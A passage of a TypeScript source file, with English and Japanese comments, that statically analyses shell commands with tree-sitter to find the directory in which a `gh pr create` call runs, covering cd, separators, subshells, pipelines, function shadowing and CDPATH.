  // enclosing が '' ならサブツリーのトップレベル、それ以外は関数名。
  const callsBy = new Map<string, Set<string>>();
  const stack: Array<{ n: ShellSyntaxNode; enclosing: string }> = [
    { n: node, enclosing: '' },
  ];
  while (stack.length > 0) {
    const { n, enclosing } = stack.pop()!;
    if (n.type === 'function_definition') {
      const name = n.childForFieldName('name')?.text ?? '';
      for (const c of n.namedChildren) stack.push({ n: c, enclosing: name });
      continue;
    }
    if (n.type === 'command') {
      const program = commandNodeProgram(n);
      if (program !== undefined) {
        let calls = callsBy.get(enclosing);
        if (!calls) {
          calls = new Set();
          callsBy.set(enclosing, calls);
        }
        calls.add(program);
      }
    }
    for (const c of n.namedChildren) stack.push({ n: c, enclosing });
  }
  const invoked = new Set<string>();
  const queue: string[] = [...(callsBy.get('') ?? [])];
  while (queue.length > 0) {
    const name = queue.pop()!;
    if (invoked.has(name)) continue;
    invoked.add(name);
    for (const called of callsBy.get(name) ?? []) queue.push(called);
  }
  return invoked;
}

/**
 * Whether a subtree contains a `gh pr create` invocation that actually
 * executes. A function definition does not run its body, so a create inside a
 * function counts only when that function is transitively invoked from an
 * executable call site; a bare definition is dormant and must not cost an
 * outer create its binding.
 *
 * 日本語
 * サブツリーに、実際に実行される `gh pr create` 呼び出しが含まれるかどうか。関数定義はその本体を
 * 実行しないので、関数内の create が数えられるのは、その関数が実行される呼び出し箇所から推移的に
 * 呼ばれる場合だけ。単なる定義は休眠状態であり、外側の create の紐付けを失わせてはならない。
 */
function subtreeRunsGhPrCreate(node: ShellSyntaxNode): boolean {
  const invoked = invokedFunctionNames(node);
  const stack: ShellSyntaxNode[] = [node];
  while (stack.length > 0) {
    const current = stack.pop()!;
    if (current.type === 'function_definition') {
      const name = current.childForFieldName('name')?.text;
      if (name && !invoked.has(name)) continue;
    }
    if (
      current.type === 'command' &&
      commandRunsGhPrCreate(createCandidateText(current))
    ) {
      return true;
    }
    stack.push(...current.namedChildren);
  }
  return false;
}

/**
 * If a declaration marks a function readonly (`readonly -f`, `declare -r -f`,
 * clustered options), return its literal function-name targets. Returns
 * undefined when the declaration does not mark a function readonly, and
 * `{ targets: undefined }` when it does but a target cannot be decoded (the
 * readonly state is then unestablished and removal must stay conservative).
 *
 * 日本語
 * 宣言が関数を readonly にする（`readonly -f`、`declare -r -f`、まとめたオプションも含む）なら、
 * 対象となるリテラルの関数名を返す。readonly にしない宣言なら undefined、readonly にするが対象を
 * デコードできない場合は `{ targets: undefined }` を返す（その場合 readonly 状態は確定せず、
 * 削除の扱いは保守的なままにする必要がある）。
 */
function readonlyFunctionDeclaration(
  node: ShellSyntaxNode,
): { targets: string[] | undefined } | undefined {
  if (node.type !== 'declaration_command') return undefined;
  const keyword = node.firstChild?.text;
  const optionChars = new Set<string>();
  for (const c of node.namedChildren) {
    if (c.type === 'word' && c.text.startsWith('-')) {
      for (const ch of c.text.slice(1)) optionChars.add(ch);
    }
  }
  const marksReadonly =
    (keyword === 'readonly' && optionChars.has('f')) ||
    ((keyword === 'declare' || keyword === 'typeset') &&
      optionChars.has('r') &&
      optionChars.has('f'));
  if (!marksReadonly) return undefined;
  const targets: string[] = [];
  for (const c of node.namedChildren) {
    if (c.type === 'word' && c.text.startsWith('-')) continue;
    const value = c.type === 'variable_name' ? c.text : literalShellValue(c);
    if (value === undefined) return { targets: undefined };
    targets.push(value);
  }
  return { targets };
}

/**
 * Decode a literal shell value (a `--repo` argument) to the string Bash would
 * pass, or undefined when it carries an expansion we cannot evaluate. Handles
 * the quoted equals form `--repo='o/r'`, which tree-sitter spells as a
 * `concatenation` of the `--repo=` word and a quoted value node.
 *
 * 日本語
 * リテラルのシェル値（`--repo` 引数など）を、Bash が実際に渡す文字列へデコードする。評価できない
 * 展開を含む場合は undefined。クォート付きの等号形式 `--repo='o/r'` も扱う（tree-sitter はこれを
 * `--repo=` という word とクォートされた値ノードの `concatenation` として表す）。
 * 【補足】ノード種別ごとの扱い: word はバックスラッシュエスケープを解除、raw_string（'…'）は中身そのまま、
 * ansi_c_string（$'…'）はエスケープ無しのときだけ、string（"…"）は展開を含まないときだけ、
 * concatenation は全部品がデコードできるときだけ連結する。
 */
function literalShellValue(
  node: ShellSyntaxNode | undefined,
): string | undefined {
  if (!node) return undefined;
  if (node.type === 'word') {
    const text = node.text;
    if (!text.includes('\\')) return text;
    // An unquoted backslash escapes the next character (`c\d` is the cd
    // builtin). Normalize `\X` to literal X; a trailing backslash with no
    // following character is not a decodable escape, so leave it unprovable
    // rather than letting the raw word fall through as a proven non-mover.
    //
    // 日本語
    // クォートされていないバックスラッシュは次の 1 文字をエスケープする（`c\d` は cd ビルトイン）。
    // `\X` をリテラルの X に正規化する。後続文字の無い末尾のバックスラッシュはデコード可能なエスケープ
    // ではないので、生の単語を「移動しないことが証明済み」として通すのではなく、証明不能のままにする。
    let decoded = '';
    for (let i = 0; i < text.length; i++) {
      if (text[i] === '\\') {
        i++;
        if (i >= text.length) return undefined;
        decoded += text[i];
      } else {
        decoded += text[i];
      }
    }
    return decoded;
  }
  if (node.type === 'raw_string') return node.text.slice(1, -1);
  if (node.type === 'ansi_c_string') {
    // `$'…'` ANSI-C quoting: without a backslash escape the content is literal;
    // with escapes it cannot be statically decoded, so leave it unprovable.
    // `$'…'` の ANSI-C クォート: バックスラッシュエスケープが無ければ中身はリテラル。
    // エスケープがあると静的にデコードできないので証明不能のままにする。
    const inner = node.text.slice(2, -1);
    return inner.includes('\\') ? undefined : inner;
  }
  if (node.type === 'string') {
    if (node.namedChildren.some((c) => c.type !== 'string_content')) {
      return undefined;
    }
    return node.namedChildren.map((c) => c.text).join('');
  }
  if (node.type === 'concatenation') {
    const parts = node.namedChildren.map(literalShellValue);
    if (parts.some((p) => p === undefined)) return undefined;
    return parts.join('');
  }
  return undefined;
}

/**
 * The text to run the execution gate over for one AST command node.
 *
 * The gate splits on shell separators without tracking quotes, so feeding it
 * a node's raw text lets a quoted argument forge a create:
 * `printf 'example; gh pr create'` splits into a segment that starts with
 * `gh pr create`, and the walk would stop on the printf at the launch
 * directory while the real create runs elsewhere. Rebuilding the segment
 * from the AST's own tokens and replacing any argument that carries a
 * separator or expansion with a placeholder keeps the gate's grammar
 * authoritative while making that forgery impossible: the executable still
 * has to be gh (or a recognised wrapper) in argument position.
 *
 * 日本語
 * AST のコマンドノード 1 つに対して、実行判定ゲート（commandRunsGhPrCreate）にかけるテキストを作る。
 *
 * ゲートはクォートを追跡せずにシェルの区切り文字で分割するため、ノードの生テキストを渡すと、
 * クォートされた引数で create を偽装できてしまう。`printf 'example; gh pr create'` は `gh pr create` で
 * 始まるセグメントに分割され、走査は起動ディレクトリの printf で止まる一方、本当の create は別の場所で
 * 実行される。AST 自身のトークンからセグメントを組み立て直し、区切り文字や展開を含む引数を
 * プレースホルダーに置き換えることで、ゲートの文法を正としたまま偽装を不可能にする。
 * 実行ファイルは依然として引数位置で gh（または認識済みのラッパー）でなければならない。
 */
function createCandidateText(node: ShellSyntaxNode): string {
  const parts: string[] = [];
  for (const child of node.namedChildren) {
    if (child.type === 'command_name') {
      // A quoted executable such as `'gh; gh pr create'` is NOT gh; copying its
      // text verbatim lets the quote-blind gate find a create inside the name
      // and stop the walk early. Sanitise it like an argument. Backslash and
      // slash stay legal so path-qualified gh (incl. Windows) still matches.
      //
      // 日本語
      // `'gh; gh pr create'` のようなクォートされた実行ファイル名は gh ではない。そのテキストをそのまま
      // コピーすると、クォートを見ないゲートが名前の中に create を見つけ、走査を早く止めてしまう。
      // 引数と同様にサニタイズする。パス付きの gh（Windows を含む）が一致し続けるよう、
      // バックスラッシュとスラッシュは許可したままにする。
      parts.push(/[;&|`$\n'"]|\s/.test(child.text) ? 'X' : child.text);
      continue;
    }
    if (child.type === 'variable_assignment') {
      // Sanitise the VALUE but keep the assignment shape. Replacing the whole
      // node with a bare token turns `GH_TOKEN=$TOK gh pr create` into
      // `X gh pr create`, which the gate no longer recognises — losing a
      // binding the unsanitised text used to make. Only the value can carry
      // a forged separator, so only the value is replaced.
      //
      // 日本語
      // 代入の形は残し、値だけをサニタイズする。ノード全体を素のトークンに置き換えると、
      // `GH_TOKEN=$TOK gh pr create` が `X gh pr create` になってゲートが認識しなくなり、
      // サニタイズ前のテキストなら成立していた紐付けを失う。偽装された区切り文字を含みうるのは値だけ
      // なので、値だけを置き換える。
      const name = child.namedChildren.find((c) => c.type === 'variable_name');
      parts.push(name ? `${name.text}=X` : 'X');
      continue;
    }
    parts.push(/[;&|`$\n]/.test(child.text) ? 'X' : child.text);
  }
  return parts.join(' ');
}

/** Whether a subtree the walk does not model may move the directory. （走査がモデル化していないサブツリーがディレクトリを移動させうるか） */
function subtreeMayChangeDirectory(node: ShellSyntaxNode): boolean {
  const stack: ShellSyntaxNode[] = [node];
  while (stack.length > 0) {
    const current = stack.pop()!;
    if (
      commandIsBuiltinDirectoryChanger(current) ||
      commandCreatesWorktree(current)
    ) {
      return true;
    }
    stack.push(...current.namedChildren);
  }
  return false;
}

/**
 * Whether a subtree may move THIS shell's directory. A `cd` inside a subshell /
 * command substitution / process substitution runs in a child and cannot move
 * this shell, so it is not counted; a worktree created even in a child still
 * lands on disk before spawn and is counted. Used where counting a child-only
 * cd would raise a spurious fallback on a run that provably did not move.
 *
 * 日本語
 * サブツリーが「このシェル」のディレクトリを移動させうるか。サブシェル / コマンド置換 / プロセス置換の
 * 中の `cd` は子プロセスで動きこのシェルを移動させられないので数えない。一方、子の中でも作成された
 * worktree は起動前にディスク上に存在することになるので数える。子だけの cd を数えると、移動しないことが
 * 証明できる実行に対して誤ったフォールバックを出してしまう場面で使う。
 */
function subtreeMayChangeDirectoryInThisShell(node: ShellSyntaxNode): boolean {
  if (subtreeCreatesWorktree(node)) return true;
  const stack: ShellSyntaxNode[] = [node];
  while (stack.length > 0) {
    const current = stack.pop()!;
    if (commandIsBuiltinDirectoryChanger(current)) return true;
    if (
      current.type === 'subshell' ||
      current.type === 'command_substitution' ||
      current.type === 'process_substitution'
    ) {
      continue;
    }
    stack.push(...current.namedChildren);
  }
  return false;
}

/**
 * Whether a subtree contains a child context (subshell / command substitution /
 * process substitution) that both may change directory AND contains the actual
 * create. Such a create runs in the child's changed directory, which this walk
 * does not attribute, so it must keep the visible fallback signal. A child-only
 * cd with the create OUTSIDE it is exempt (it provably did not move this shell).
 * A child context inside a dormant (uncalled) function body does not execute, so
 * it is skipped just like the other scans skip dormant bodies.
 *
 * 日本語
 * サブツリーに、ディレクトリを変えうる「かつ」実際の create を含む子コンテキスト（サブシェル / コマンド置換 /
 * プロセス置換）があるか。そのような create は子の移動後のディレクトリで実行され、この走査では帰属先を
 * 特定しないので、目に見えるフォールバック通知を残す必要がある。create がその外側にある子だけの cd は
 * 対象外（このシェルを移動させないことが証明できる）。休眠中（呼ばれない）の関数本体内の子コンテキストは
 * 実行されないので、他の走査と同様にスキップする。
 */
function subtreeHasCreateInMovingChild(node: ShellSyntaxNode): boolean {
  const invoked = invokedFunctionNames(node);
  const stack: ShellSyntaxNode[] = [node];
  while (stack.length > 0) {
    const current = stack.pop()!;
    if (current.type === 'function_definition') {
      const name = current.childForFieldName('name')?.text;
      if (name && !invoked.has(name)) continue;
    }
    if (
      (current.type === 'subshell' ||
        current.type === 'command_substitution' ||
        current.type === 'process_substitution') &&
      subtreeRunsGhPrCreate(current) &&
      subtreeMayChangeDirectory(current)
    ) {
      return true;
    }
    stack.push(...current.namedChildren);
  }
  return false;
}

/**
 * Whether the command assigns `CDPATH` anywhere, as a leading assignment
 * (`CDPATH=/x cd sub`) or a declaration (`export CDPATH=/x`). CDPATH makes
 * the shell search its entries before the working directory, so a RELATIVE
 * `cd sub` can land outside the repo while looking provable; an absolute
 * target is unaffected. Ambient CDPATH from the inherited environment is
 * out of scope — the walk models the command, not the environment.
 *
 * 日本語
 * コマンドがどこかで `CDPATH` を代入するかどうか（先頭代入 `CDPATH=/x cd sub` や宣言 `export CDPATH=/x`）。
 * CDPATH があるとシェルは作業ディレクトリより先にその各エントリを検索するので、「相対パス」の
 * `cd sub` は証明できそうに見えてもリポジトリ外に着地しうる。絶対パスの行き先には影響しない。
 * 継承した環境にもともとある CDPATH は対象外 — この走査がモデル化するのはコマンドであって環境ではない。
 */
function assignsCdpath(node: ShellSyntaxNode): boolean {
  const stack: ShellSyntaxNode[] = [node];
  while (stack.length > 0) {
    const current = stack.pop()!;
    if (
      current.type === 'variable_assignment' &&
      current.namedChildren.some(
        (c) => c.type === 'variable_name' && c.text === 'CDPATH',
      )
    ) {
      return true;
    }
    stack.push(...current.namedChildren);
  }
  return false;
}

/**
 * A `cd`/`pushd` target provable without running the command: a plain word
 * or string carrying no expansion, substitution, tilde, glob, brace or
 * escape. Returns undefined for everything else — including bare `cd`
 * (goes to `$HOME`), `cd -` (previous directory), and any quoted form whose
 * content tree-sitter had to split into expansion nodes.
 *
 * 日本語
 * コマンドを実行せずに証明できる `cd`/`pushd` の行き先: 展開・置換・チルダ・グロブ・波括弧・エスケープを
 * 含まない素の単語または文字列。それ以外はすべて undefined を返す。これには素の `cd`（`$HOME` へ移動）、
 * `cd -`（直前のディレクトリ）、および tree-sitter が中身を展開ノードに分割せざるを得なかった
 * クォート形式も含まれる。
 */
function literalCdTarget(node: ShellSyntaxNode): string | undefined {
  let target: ShellSyntaxNode | undefined;
  for (const arg of node.namedChildren) {
    if (arg.type === 'command_name' || arg.type === 'variable_assignment') {
      continue;
    }
    // `cd -L dir` / `cd -- dir`: skip option words, but `cd -` on its own
    // is the previous-directory form and must reach the checks below.
    // `cd -L dir` / `cd -- dir`: オプション語は飛ばすが、単独の `cd -` は「直前のディレクトリ」形式
    // なので、下の判定まで到達させる必要がある。
    if (arg.type === 'word' && arg.text.startsWith('-') && arg.text !== '-') {
      continue;
    }
    target = arg;
    break;
  }
  if (target === undefined) return undefined;
  let text: string;
  if (target.type === 'word') {
    text = target.text;
  } else if (target.type === 'raw_string') {
    // Single quotes are wholly literal in bash — no expansion is possible
    // inside them — so the body is the path with the quotes removed.
    // bash のシングルクォートは完全にリテラル（内部で展開は起きない）なので、クォートを除いた中身がパスになる。
    text = target.text.slice(1, -1);
  } else if (target.type === 'string') {
    // A double-quoted path is literal only when its body is plain content;
    // `"$HOME/x"` and `"$(pwd)/x"` carry expansion children instead.
    // ダブルクォートのパスがリテラルなのは中身が素の内容だけのとき。
    // `"$HOME/x"` や `"$(pwd)/x"` は代わりに展開の子ノードを持つ。
    if (target.namedChildren.some((c) => c.type !== 'string_content')) {
      return undefined;
    }
    text = target.namedChildren.map((c) => c.text).join('');
  } else {
    return undefined;
  }
  // `-` is bash's previous-directory form, not a path named "-".
  // `-` は bash の「直前のディレクトリ」形式であり、"-" という名前のパスではない。
  if (text.length === 0 || text === '-' || text.startsWith('~'))
    return undefined;
  if (/[$`\\*?[\]{}]/.test(text)) return undefined;
  return text;
}

/**
 * Resolve the directory the first `gh pr create` in `command` runs in, so
 * both attribution legs ask gh about the repo the create actually targeted.
 * A model-authored `cd <worktree> && gh pr create` without the `directory`
 * param otherwise resolves the launch directory's branch — which has no PR
 * — and the binding declines silently.
 *
 * A directory is carried forward only across `&&`, the one separator that
 * proves the preceding `cd` succeeded. Across `;`, a newline, `&` or `||`
 * the next statement runs regardless of (or only on failure of) the previous
 * one, so a skipped, failed or backgrounded `cd` never moved us; carrying it
 * would query a directory the create never ran in and lose a binding the
 * launch directory would have made.
 *
 * The walk is otherwise static and fails closed: it never runs the command,
 * never guesses an expansion, and returns `opaque` for every directory
 * change it cannot prove (`cd $VAR`, `cd ~`, `cd -`, `popd`, a `pushd +N`
 * stack rotation, a subshell or control-flow body that moves the directory,
 * an `env -C`/`sudo -D` wrapper, `eval`/`source`/`.`, a `CDPATH` that
 * reroutes a relative target). `opaque` keeps the launch directory, so this
 * can only add bindings, never remove one. A parse failure or an error node
 * returns `launch`: the parser proved nothing, so behaviour is unchanged.
 *
 * Create recognition reuses `commandRunsGhPrCreate` rather than restating
 * its closed grammar, but over text rebuilt from the AST's own tokens (see
 * `createCandidateText`) so a quoted argument cannot forge a create. The
 * walk stops at the first create — the gate binds one PR, so a later `cd`
 * or a `|| gh pr view` retry tail cannot change the answer.
 *
 * 日本語
 * `command` 内の最初の `gh pr create` が実行されるディレクトリを解決し、帰属処理の両経路が create が
 * 実際に対象としたリポジトリについて gh に問い合わせられるようにする。モデルが `directory` パラメータ
 * 無しで `cd <worktree> && gh pr create` と書くと、通常は起動ディレクトリのブランチ（PR が無い）を
 * 解決してしまい、紐付けが黙って見送られる。
 *
 * ディレクトリを引き継ぐのは `&&` をまたぐ場合だけ。`&&` は直前の `cd` が成功したことを証明する唯一の
 * 区切り文字である。`;`、改行、`&`、`||` の後の文は、前の文の結果に関係なく（または失敗時だけ）実行される
 * ので、スキップ・失敗・バックグラウンド化された `cd` は我々を移動させていない。それを引き継ぐと、
 * create が実行されていないディレクトリに問い合わせ、起動ディレクトリなら成立した紐付けを失う。
 *
 * それ以外では走査は静的で、安全側に倒れる（fail closed）。コマンドを実行せず、展開を推測せず、
 * 証明できないディレクトリ変更（`cd $VAR`、`cd ~`、`cd -`、`popd`、`pushd +N` のスタック回転、
 * ディレクトリを移動するサブシェルや制御構文の本体、`env -C`/`sudo -D` ラッパー、`eval`/`source`/`.`、
 * 相対パスの行き先を変える `CDPATH`）にはすべて `opaque` を返す。`opaque` は起動ディレクトリを維持するので、
 * この処理は紐付けを増やすだけで減らすことはない。パース失敗やエラーノードは `launch` を返す
 * （パーサーが何も証明していないので、挙動は変わらない）。
 *
 * create の認識は、閉じた文法を書き直すのではなく `commandRunsGhPrCreate` を再利用するが、AST 自身の
 * トークンから組み立て直したテキスト（`createCandidateText` 参照）に対して行うので、クォートされた
 * 引数で create を偽装できない。走査は最初の create で止まる — ゲートが紐付けるのは 1 つの PR なので、
 * その後の `cd` や `|| gh pr view` の再試行部分で答えが変わることはない。
 * 【補足】呼び出し元は本ファイル内の ShellToolInvocation（gh pr create 後のセッション PR 紐付け処理）。
 */
async function resolveGhPrCreateDirectory(
  command: string,
  launchDir: string,
): Promise<GhPrCreateDirectory> {
  let tree: Parser.Tree;
  try {
    tree = await parseShellCommand(command);
  } catch {
    return { kind: 'launch' };
  }
  try {
    const root = tree.rootNode;
    if (root.hasError) return { kind: 'launch' };

    let found: string | undefined;
    let createRepo: string | undefined;
    let opaque = false;
    let lastpipeEnabled = false;
    // Set when a `shopt -s lastpipe` may run but is not guaranteed (behind
    // `&&` / `||` / `&`). Lastpipe is then neither proven on nor proven off, so
    // a pipeline's final element may still run in this shell: its possible
    // parent effects must be preserved, not discarded as child-only.
    //
    // 日本語
    // `shopt -s lastpipe` が実行されうるが保証はされない（`&&` / `||` / `&` の後ろにある）ときに立てる。
    // その場合 lastpipe は有効とも無効とも証明されず、パイプラインの最後の要素がこのシェルで実行される
    // 可能性が残るので、親シェルへの影響の可能性を「子だけ」として捨てずに保持しなければならない。
    // 【補足】bash は通常パイプラインの各要素をサブシェルで実行するが、lastpipe 有効時は最後の要素だけ
    // 現在のシェルで実行するため、そこでの cd が効いてしまう。
    let lastpipeUncertain = false;
    const cdpathSet = assignsCdpath(root);
    // Function definitions take effect only when the walk reaches them in the
    // current shell. Pre-scanning the whole tree would let a definition AFTER
    // the create (or inside a subshell) wrongly shadow an earlier cd.
    //
    // 日本語
    // 関数定義が効力を持つのは、現在のシェルで走査がそこに到達したときだけ。木全体を事前走査すると、
    // create より「後」（またはサブシェル内）の定義が、それより前の cd を誤って上書き（shadow）してしまう。
    // 【補足】例: `cd() { :; }` と定義されると以後の cd はビルトインではなくその関数になる。
    const shadowed = new Set<string>();
    // Functions marked readonly (`readonly -f`, `declare -r -f`) cannot be
    // removed by `unset -f`, so their shadow must survive an unset attempt.
    // readonly 指定（`readonly -f`、`declare -r -f`）された関数は `unset -f` で削除できないので、
    // その上書き状態は unset の試みを経ても残らなければならない。
    const readonlyFunctions = new Set<string>();
    // Set when a readonly declaration's target cannot be decoded: the readonly
    // state is then unestablished, so no shadow may be lifted.
    // readonly 宣言の対象をデコードできなかったときに立てる。その場合 readonly 状態は確定しないので、
    // どの上書き（shadow）も解除してはならない。
    let readonlyUncertain = false;

    // 【補足】visit は AST ノードを再帰的にたどり、「そのノード実行後のディレクトリ」を返す内部関数（アロー関数）。
    // - dir: そのノードに入る時点の推定ディレクトリ
    // - guaranteed: そのノードが確実に現在のシェルで実行されるか（&&/||/& の後ろやリダイレクト下では false）
    // 外側の変数 found（create 発見時のディレクトリ）と opaque（証明不能）を副作用で更新し、どちらかが
    // 確定したら以降の走査を打ち切る。
    const visit = (
      node: ShellSyntaxNode,
      dir: string,
      guaranteed = true,
    ): string => {
      if (found !== undefined || opaque) return dir;
      switch (node.type) {
        case 'program':
        case 'list': {
          // A directory may only be carried into a statement whose execution
          // is gated on the previous one SUCCEEDING. `&&` is the only
          // separator that proves it: with `;`, a newline, or `&` the next
          // statement runs regardless, so a `cd` that failed (missing
          // target), was skipped (`false && cd w`), or ran in a background
          // subshell (`cd w &`) never moved us — and carrying it anyway
          // would query a directory the create never ran in.
          //
          // `||` is ambiguous in BOTH directions: the right branch runs only
          // when the left failed, so a cd on the right may never execute
          // (`true || cd w` skips it), and a cd on the left may have failed.
          // Either side being able to move the directory makes the outcome
          // unprovable. A create already found is unaffected, so
          // `cd w && gh pr create || gh pr view` still attributes in `w`.
          //
          // 日本語
          // ディレクトリを引き継いでよいのは、直前の文が「成功したこと」を実行条件とする文に対してだけ。
          // それを証明する区切り文字は `&&` だけである。`;`、改行、`&` の後の文は無条件に実行されるので、
          // 失敗した（行き先が無い）、スキップされた（`false && cd w`）、またはバックグラウンドのサブシェルで
          // 実行された（`cd w &`）`cd` は我々を移動させていない。それでも引き継ぐと、create が実行されて
          // いないディレクトリに問い合わせることになる。
          //
          // `||` は両方向に曖昧である。右側は左側が失敗したときだけ実行されるので、右側の cd は実行されない
          // かもしれず（`true || cd w` ではスキップ）、左側の cd は失敗したかもしれない。どちら側でも
          // ディレクトリを移動しうるなら結果は証明不能になる。すでに見つかった create には影響しないので、
          // `cd w && gh pr create || gh pr view` は引き続き `w` に帰属する。
          let current = dir;
          let separator: string | undefined;
          const children = node.children;
          for (let i = 0; i < children.length; i++) {
            const child = children[i]!;
            if (!child.isNamed) {
              separator = child.text;
              continue;
            }
            // A comment is not a statement. Skipping it must not consume the
            // pending operator, or `cd w && # note` + newline + `gh pr
            // create` loses the `&&` that proves the cd succeeded.
            // コメントは文ではない。読み飛ばす際に保留中の演算子を消費してはならない。さもないと
            // `cd w && # note` + 改行 + `gh pr create` で、cd の成功を証明する `&&` が失われる。
            if (child.type === 'comment') continue;
            if (found !== undefined || opaque) return current;
            if (separator === '||') {
              if (
                path.resolve(current) !== path.resolve(dir) ||
                subtreeMayChangeDirectoryInThisShell(child)
              ) {
                opaque = true;
                return current;
              }
            } else if (
              separator !== '&&' &&
              path.resolve(current) !== path.resolve(dir)
            ) {
              opaque = true;
              return current;
            }
            // A statement behind `&&` / `||` may be skipped (its execution
            // depends on the previous result, which we do not evaluate), and a
            // statement terminated by `&` runs in a background subshell. None
            // is guaranteed to run in THIS shell, so side-effects that REMOVE a
            // conservative protection (lifting a function shadow via
            // `unset -f`) must not apply to them.
            //
            // 日本語
            // `&&` / `||` の後ろの文はスキップされうる（実行は前の結果次第で、我々はそれを評価しない）。
            // また `&` で終わる文はバックグラウンドのサブシェルで実行される。いずれも「このシェル」で
            // 実行される保証が無いので、保守的な保護を「外す」副作用（`unset -f` による関数上書きの解除）を
            // それらに適用してはならない。
            let backgrounded = false;
            for (let j = i + 1; j < children.length; j++) {
              const next = children[j]!;
              if (next.isNamed) break;
              if (next.text === '&') {
                backgrounded = true;
                break;
              }
            }
            const conditional =
              separator === '&&' || separator === '||' || backgrounded;
            current = visit(child, current, guaranteed && !conditional);
            separator = undefined;
          }
          return current;
        }
        case 'pipeline': {
          // Bash runs pipeline elements in subshells, so a `cd` inside one
          // does not leak. With `shopt -s lastpipe` ONLY the final element runs
          // in THIS shell; every preceding element is still a subshell, so its
          // function/readonly/shopt state must be isolated, not leaked.
          //
          // 日本語
          // bash はパイプラインの各要素をサブシェルで実行するので、その中の `cd` は外に漏れない。
          // `shopt -s lastpipe` 下では「最後の要素だけ」がこのシェルで実行され、それより前の要素は依然として
          // サブシェルなので、それらの関数/readonly/shopt の状態は漏らさず隔離しなければならない。
          // 【補足】隔離は「状態を保存 → visit → 復元」の手順で実装している。
          const elements = node.namedChildren;
          for (let i = 0; i < elements.length; i++) {
            const isLast = i === elements.length - 1;
            if (isLast && lastpipeEnabled) {
              visit(elements[i]!, dir, guaranteed);
              continue;
            }
            if (isLast && lastpipeUncertain) {
              // Enablement is unproven, so the final element MAY run in this
              // shell. Keep its possible parent effects (readonly / shadow)
              // by not isolating it, but do not grant it guaranteed
              // shadow-removing execution.
              // 有効化が証明されていないので、最後の要素はこのシェルで実行される「かもしれない」。
              // 隔離せずに親への影響の可能性（readonly / shadow）は残すが、上書き解除を伴う
              // 「確実な実行」の扱いは与えない。
              visit(elements[i]!, dir, false);
              continue;
            }
            const savedShadowed = new Set(shadowed);
            const savedReadonly = new Set(readonlyFunctions);
            const savedUncertain = readonlyUncertain;
            const savedLastpipe = lastpipeEnabled;
            const savedLastpipeUncertain = lastpipeUncertain;
            visit(elements[i]!, dir, false);
            shadowed.clear();
            for (const name of savedShadowed) shadowed.add(name);
            readonlyFunctions.clear();
            for (const name of savedReadonly) readonlyFunctions.add(name);
            readonlyUncertain = savedUncertain;
            lastpipeEnabled = savedLastpipe;
            lastpipeUncertain = savedLastpipeUncertain;
          }
          // Only the FINAL element may run in this shell under lastpipe; a cd
          // in a preceding element is a child and cannot move us.
          // lastpipe 下でこのシェルで実行されうるのは「最後の」要素だけ。前の要素の cd は子なので我々を移動させない。
          const lastElement = elements[elements.length - 1];
          if (
            (lastpipeEnabled || lastpipeUncertain) &&
            lastElement &&
            subtreeMayChangeDirectoryInThisShell(lastElement)
          ) {
            opaque = true;
          }
          return dir;
        }
        case 'redirected_statement': {
          let current = dir;
          for (const child of node.namedChildren) {
            if (child.type.endsWith('_redirect')) continue;
            // The redirection is set up before the command runs and can fail
            // (e.g. a missing parent directory), so the command — and any
            // `unset -f` it contains — is not guaranteed to execute.
            // リダイレクトはコマンド実行前に準備され、失敗しうる（例: 親ディレクトリが無い）ので、
            // コマンド（とそれに含まれる `unset -f`）が実行される保証は無い。
            current = visit(child, current, false);
          }
          return current;
        }
        case 'function_definition': {
          const name = node.childForFieldName('name')?.text;
          if (name) shadowed.add(name);
          // The body executes only if the function is called. If it can move
          // the directory itself, no later invoke can be attributed safely.
          // 本体は関数が呼ばれたときだけ実行される。本体自体がディレクトリを移動しうるなら、
          // 以後のどの呼び出しも安全に帰属先を決められない。
          if (subtreeMayChangeDirectory(node)) opaque = true;
          return dir;
        }
        case 'declaration_command': {
          // `readonly -f cd` / `declare -r -f cd` (including clustered options
          // and quoted targets) mark a function readonly; a later `unset -f`
          // cannot remove it, so its shadow must survive. Marking conservatively
          // (even if the declaration is skipped) only ever keeps a shadow.
          // `readonly -f cd` / `declare -r -f cd`（まとめたオプションやクォートされた対象も含む）は関数を
          // readonly にする。以後の `unset -f` では削除できないので、その上書きは残る必要がある。
          // 保守的に記録しても（宣言がスキップされた場合でも）上書きを「残す」方向にしか働かない。
          const readonlyDecl = readonlyFunctionDeclaration(node);
          if (readonlyDecl) {
            if (readonlyDecl.targets === undefined) {
              readonlyUncertain = true;
            } else {
              for (const t of readonlyDecl.targets) readonlyFunctions.add(t);
            }
          }
          // A declaration can create a worktree inside a command substitution
          // (`export WT="$(git worktree add …)"`); that filesystem effect
          // survives the child and must fail closed. A child-only cd (no
          // worktree) cannot move this shell and must NOT force a fallback.
          // 宣言はコマンド置換の中で worktree を作成しうる（`export WT="$(git worktree add …)"`）。その
          // ファイルシステムへの影響は子が終わっても残るので、安全側に倒す必要がある。子だけの cd
          // （worktree 無し）はこのシェルを移動させられないので、フォールバックを強制してはならない。
          if (subtreeCreatesWorktree(node)) opaque = true;
          return dir;
        }
        case 'unset_command': {
          // `unset -f cd` restores the builtin, lifting the shadow — but only
          // when the unset is GUARANTEED to execute AND provably succeeds.
          // Behind `&&` / `||` / `&` (e.g. `false && unset -f cd`) it may be
          // skipped; under a failed redirection it never runs; and a readonly
          // function cannot be removed. In all of those the shadow must be
          // kept; lifting it would treat a later no-op function call as the
          // real builtin and query a directory the create never ran in. Only
          // literal function names can be removed; an expanded name stays
          // conservative.
          //
          // 日本語
          // `unset -f cd` はビルトインを復元し上書きを解除する — ただし unset が「確実に実行され」かつ
          // 「成功が証明できる」場合に限る。`&&` / `||` / `&` の後ろ（例: `false && unset -f cd`）では
          // スキップされうるし、失敗したリダイレクトの下では実行されず、readonly 関数は削除できない。
          // これらすべての場合で上書きは維持しなければならない。解除すると、後続の何もしない関数呼び出しを
          // 本物のビルトインとして扱い、create が実行されていないディレクトリに問い合わせてしまう。
          // 削除できるのはリテラルの関数名だけで、展開された名前は保守的なままにする。
          if (!guaranteed) return dir;
          const hasFunctionFlag = node.namedChildren.some(
            (c) => c.type === 'word' && c.text === '-f',
          );
          if (hasFunctionFlag) {
            const targets = node.namedChildren.filter((c) => c.type !== 'word');
            if (targets.every((c) => c.type === 'variable_name')) {
              // If the readonly state is unestablished, or any target is
              // readonly, the removal is not provably successful, so keep the
              // shadows rather than clearing them.
              // readonly 状態が確定していない、またはいずれかの対象が readonly なら、削除の成功は
              // 証明できないので、上書きを消さずに維持する。
              if (
                !readonlyUncertain &&
                !targets.some((t) => readonlyFunctions.has(t.text))
              ) {
                for (const t of targets) shadowed.delete(t.text);
              }
            } else {
              opaque = true;
            }
          }
          return dir;
